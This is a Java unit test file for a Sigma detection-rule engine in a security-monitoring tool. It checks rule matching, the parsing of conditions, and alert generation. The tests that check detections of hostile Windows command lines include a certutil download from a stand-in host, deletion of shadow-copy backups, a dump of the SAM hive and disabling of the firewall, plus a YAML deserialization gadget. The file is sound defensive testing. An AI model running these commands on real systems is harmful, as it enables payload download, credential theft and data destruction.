package socdesk;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import socdesk.detect.RuleInfo;
import socdesk.model.Alert;
import socdesk.model.EventType;
import socdesk.model.LogEvent;
import socdesk.model.Settings;
import socdesk.model.Severity;
import socdesk.model.Tactic;
import socdesk.sigma.RuleBook;
import socdesk.sigma.RuleProblem;
import socdesk.sigma.SigmaRule;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

class SigmaTest {
    @TempDir
    Path folder;

    static LogEvent command(String text) {
        return new LogEvent(TestEvents.NOON, "Windows", EventType.COMMAND, "", "sam", text, 0,
                Map.of("commandline", text, "image", "C:\\Windows\\" + text.split(" ")[0]));
    }

    static SigmaRule rule(String detection) throws RuleProblem {
        return SigmaRule.read("title: Test\nlevel: high\ntags: [attack.execution, attack.t1059.001]\n"
                + "logsource: {product: windows, category: process_creation}\ndetection:\n" + detection, RuleInfo.Origin.YOURS);
    }

    static boolean matches(String detection, String text) throws RuleProblem {
        return rule(detection).matches(command(text));
    }

    @Test
    void valuesMatchTheWaySigmaSays() throws RuleProblem {
        String only = "  a: {%s}\n  condition: a\n";
        assertTrue(matches(only.formatted("CommandLine: 'EVIL.exe -x'"), "evil.exe -x"));
        assertFalse(matches(only.formatted("CommandLine: evil.exe"), "evil.exe -x"));
        assertTrue(matches(only.formatted("CommandLine: 'evil*-?'"), "evil.exe -x"));
        assertFalse(matches(only.formatted("CommandLine|contains: 'e\\*x'"), "evil.exe"));
        assertTrue(matches(only.formatted("CommandLine|contains: 'a\\*b'"), "run a*b"));
        assertTrue(matches(only.formatted("Image|endswith: '\\evil.exe'"), "evil.exe -x"));
        assertTrue(matches(only.formatted("CommandLine|contains: [no, evil]"), "evil.exe"));
        assertFalse(matches(only.formatted("CommandLine|contains|all: [no, evil]"), "evil.exe"));
        assertTrue(matches(only.formatted("CommandLine|contains|windash: ' -x'"), "evil.exe /x"));
        assertTrue(matches(only.formatted("CommandLine|re: 'e[v]il'"), "evil.exe"));
        assertTrue(matches(only.formatted("ParentImage: null"), "evil.exe"));
        assertFalse(matches(only.formatted("ParentImage|contains: x"), "evil.exe"));
    }

    @Test
    void conditionsFollowTheRightOrder() throws RuleProblem {
        String parts = "  a: {CommandLine|contains: a}\n  b: {CommandLine|contains: b}\n  c1: {CommandLine|contains: c}\n"
                + "  c2: {CommandLine|contains: d}\n  condition: ";
        assertTrue(matches(parts + "a or b and c1\n", "a"));
        assertFalse(matches(parts + "(a or b) and c1\n", "a"));
        assertTrue(matches(parts + "a and not b\n", "a"));
        assertTrue(matches(parts + "1 of c*\n", "d"));
        assertFalse(matches(parts + "all of c*\n", "d"));
        assertTrue(matches(parts + "all of them\n", "abcd"));
        assertFalse(matches(parts + "not 1 of them\n", "b"));
    }

    @Test
    void networksAndNumbers() throws RuleProblem {
        String start = "title: T\nlogsource: {category: webserver}\ndetection:\n  a: {";
        LogEvent event = TestEvents.web("/", 404, 0); // from 192.0.2.7
        assertTrue(SigmaRule.read(start + "c-ip|cidr: 192.0.2.0/24}\n  condition: a", RuleInfo.Origin.YOURS).matches(event));
        assertFalse(SigmaRule.read(start + "c-ip|cidr: 10.0.0.0/8}\n  condition: a", RuleInfo.Origin.YOURS).matches(event));
        assertTrue(SigmaRule.read(start + "sc-status|gte: 400}\n  condition: a", RuleInfo.Origin.YOURS).matches(event));
    }

    @Test
    void rulesThatCannotWorkAreRefusedWithAReason() {
        for (String broken : List.of("  a: {Colour: red}\n  condition: a", "  a: {CommandLine|base64: x}\n  condition: a",
                "  a: {CommandLine: x}\n  condition: b", "  a: {CommandLine: x}\n  condition: (a", "  a: {CommandLine: x}\n  condition: a a",
                "  a: {CommandLine: x}\n  condition: a and", "  a: {CommandLine|re: '['}\n  condition: a", "  a: {}\n  condition: a",
                "  a: {CommandLine: x}\n", "  a: [", "  a: {CommandLine: x}\n  timeframe: 5m\n  condition: a")) {
            assertThrows(RuleProblem.class, () -> rule(broken), broken);
        }
        for (String broken : List.of("", "hello", "title: x", "!!javax.script.ScriptEngineManager []")) {
            assertThrows(RuleProblem.class, () -> SigmaRule.read(broken, RuleInfo.Origin.YOURS), broken);
        }
    }

    @Test
    void aMatchBecomesAnAlert() throws RuleProblem {
        Alert alert = rule("  a: {CommandLine|contains: evil}\n  condition: a")
                .check(List.of(command("evil.exe"), command("fine.exe"), command("evil.exe")), Settings.STANDARD).get(0);
        assertEquals(Severity.HIGH, alert.severity());
        assertEquals(Tactic.EXECUTION, alert.tactic());
        assertEquals("T1059.001", alert.technique());
        assertEquals("sam", alert.who());
        assertEquals(2, alert.evidence().size());
    }

    @Test
    void theRulesFolderIsReadAndMistakesAreListed() throws IOException {
        String good = "title: Mine\nlogsource: {category: webserver}\ndetection:\n  a: {c-ip: 192.0.2.7}\n  condition: a\n";
        Files.createDirectories(folder.resolve("team"));
        Files.writeString(folder.resolve("team/good.yml"), good);
        Files.writeString(folder.resolve("zz-copy.yml"), good);
        Files.writeString(folder.resolve("zz-broken.yaml"), "title: Broken");
        Files.writeString(folder.resolve("notes.txt"), "not a rule");
        RuleBook book = RuleBook.load(folder);
        assertEquals(1, book.rules().stream().filter(r -> r.about().get(0).origin() == RuleInfo.Origin.YOURS).count());
        assertEquals(2, book.problems().size());
        assertTrue(book.problems().get(0).startsWith("zz-broken.yaml: "));
    }

    @Test
    void bundledRulesFindAttacksAndLeaveNormalWorkAlone() throws IOException {
        List<SigmaRule> rules = RuleBook.load(folder).rules();
        assertEquals(List.of(), RuleBook.load(folder).problems());
        Map<String, String> attacks = Map.of(
                "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0A", "Hidden PowerShell command",
                "certutil.exe -urlcache -f http://bad.example/a a.exe", "Download with a Windows tool",
                "vssadmin.exe delete shadows /all", "Backups deleted",
                "reg.exe save HKLM\\SAM sam.hive", "Passwords copied from memory",
                "netsh.exe advfirewall set allprofiles state off", "Windows protection turned off",
                "net.exe group \"domain admins\" /domain", "Looking around a Windows network");
        attacks.forEach((text, name) -> assertEquals(List.of(name), rules.stream().filter(r -> r.matches(command(text)))
                .map(r -> r.about().get(0).name()).toList(), text));
        for (String text : List.of("powershell.exe -File backup.ps1", "certutil.exe -hashfile a.iso SHA256", "vssadmin.exe list shadows",
                "reg.exe query HKLM\\Software", "netsh.exe wlan show profiles", "net.exe use Z: \\\\server\\share",
                "powershell.exe -ExecutionPolicy Bypass -File C:\\longfilename1234567.ps1")) {
            assertTrue(rules.stream().noneMatch(r -> r.matches(command(text))), text);
        }
    }
}
